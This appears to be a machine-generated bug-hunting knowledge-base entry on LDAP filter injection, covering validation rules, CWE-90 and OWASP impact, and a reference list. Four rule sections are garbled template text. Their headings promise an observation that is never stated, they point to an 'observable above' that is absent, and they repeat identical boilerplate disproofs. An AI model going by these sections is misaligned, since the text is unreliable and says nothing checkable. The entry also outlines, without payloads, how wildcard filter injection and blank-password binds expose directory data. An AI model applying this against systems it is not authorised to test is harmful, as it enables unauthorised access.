**To decide this case, observe: How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable.**

Derived from ldap.fp_rule.an_empty_result_on_an_injection_string_means_no_bug_not_a_failed_attack, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (ldap.fp_rule.an_empty_result_on_an_injection_string_means_no_bug_not_a_failed_attack) states the full boundary.

**To decide this case, observe: How to apply it in the field: treat this as the bypass it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable.**

Derived from ldap.bypass.blank_password_bind_is_an_auth_bypass_only_if_the_directory_accepts_it, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (ldap.bypass.blank_password_bind_is_an_auth_bypass_only_if_the_directory_accepts_it) states the full boundary.

**LDAP filter injection is proved by adding LDAP filter syntax to a search parameter and observing the search return all entries instead of one.**

Mechanism: LDAP filter injection adds filter operators to the search input, so a wildcard filter returns all directory entries. Record the full request and response pair so the finding can be rechecked from the evidence alone. Compare the probe response against a baseline response for a legitimate caller. Boundary of the rule: if the probe response matches the baseline in every observable field, the described behaviour is not present on this target and the technique does not apply.

*Disproof:* Refuted when the filter syntax is escaped and the search returns only the expected entry, identical to the baseline.

**To decide this case, observe: How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable.**

Derived from ldap.fp_rule.a_login_bypass_needs_proved_filter_semantics_not_just_a_wildcard_response, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (ldap.fp_rule.a_login_bypass_needs_proved_filter_semantics_not_just_a_wildcard_response) states the full boundary.

**To decide this case, observe: How to apply it in the field: treat this as the validation it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable.**

Derived from ldap.validation.prove_filter_injection_with_a_presence_filter_returning_extra_entries, which states the false-positive boundary for this class. The observable above is what separates a real finding from the pattern that only looks like one. A hunter who cannot produce this observation in a request/response pair does not have a finding yet.

*Disproof:* This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (ldap.validation.prove_filter_injection_with_a_presence_filter_returning_extra_entries) states the full boundary.

## Impact

**LDAP injection (CWE-90) is an OWASP A03:2021 injection weakness that, when exploitable, undermines confidentiality, integrity, and availability of directory-backed data.**

CWE-90 describes improper neutralization of special elements in an LDAP query. Its impact table lists: Execute Unauthorized Code or Commands; Read Application Data; Modify Application Data, with Scope Confidentiality, Integrity, and Availability (cwe.mitre.org/data/definitions/90.html). The OWASP WSTG confirms that a successful LDAP injection lets a tester access unauthorized content, evade application restrictions, gather unauthorized information, and add or modify objects inside the LDAP tree (owasp.github.io/.../06-LDAP_Injection).

*Disproof:* LDAP injection is not confined to reading directory content: the same filter manipulation can alter or insert objects and, in some configurations, be abused to cause denial of service through expensive or repeated searches. Treating it as a read-only data-leakage issue underestimates its impact.

## Related Bug Classes

Not yet researched.

## References

- **blackhillsinfosec.com** (blog)
  - <https://www.blackhillsinfosec.com/abusing-active-directory-certificate-services-part-3>
  - <https://www.blackhillsinfosec.com/bypass-ntlm-message-integrity-check-drop-the-mic>
  - <https://www.blackhillsinfosec.com/one-active-directory-account-can-be-your-best-early-warning>
- **cert-portal.siemens.com** (research)
  - <https://cert-portal.siemens.com/productcert/html/ssa-314390.html>
- **cheatsheetseries.owasp.org** (reference)
  - <https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html>
  - <https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html>
- **cloud.google.com** (advisory)
  - <https://cloud.google.com/blog/topics/threat-intelligence/defending-against-active-exploitation-of-citrix-netscaler-adc-and-gateway-appliances>
  - <https://cloud.google.com/blog/topics/threat-intelligence/staying-ahead-of-adversarial-ai-through-agentic-source-code-review>
- **cwe.mitre.org** (cwe)
  - <https://cwe.mitre.org/data/definitions/90.html>
- **db.gcve.eu** (reference)
  - <https://db.gcve.eu/cwe/CWE-90>
- **github.com** (research)
  - <https://github.com/dmbs335/the-map/blob/main/02-auth/authentication-bypass-and-sso.md>
- **learn.microsoft.com** (docs)
  - <https://learn.microsoft.com/en-us/windows/win32/adsi/search-filter-syntax>
- **mathworks.com** (reference)
  - <https://www.mathworks.com/help/bugfinder/ref/cwe90.html>
- **openldap.org** (writeup)
  - <https://www.openldap.org/doc/admin24/security.html>
- **owasp.github.io** (reference)
  - <https://owasp.github.io/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Injection/06-LDAP_Injection>
- **php.net** (writeup)
  - <https://www.php.net/manual/en/function.ldap-escape.php>
- **portswigger.net** (practitioner)
  - <https://portswigger.net/kb/issues/00100500_ldap-injection>
  - <https://portswigger.net/research/hidden-oauth-attack-vectors>
- **rfc-editor.org** (writeup)
  - <https://www.rfc-editor.org/rfc/rfc4511.txt>
  - <https://www.rfc-editor.org/rfc/rfc4515.html>
- **trustedsec.com** (writeup)
  - <https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc>
  - <https://trustedsec.com/blog/exploring-ntds-dit-part-1-cracking-the-surface-with-dit-explorer>
  - <https://trustedsec.com/blog/kerberos-with-titanis>
  - <https://trustedsec.com/blog/ldap-channel-binding-and-ldap-signing>
- **xygeni.io** (practitioner)
  - <https://xygeni.io/iw/sscs-glossary/what-is-ldap-injection/>

Every item above is gated on >= 2 distinct publisher hosts (`wks/quality.py`, rule R1). Publisher diversity, not citation count, is what makes these corroborated.
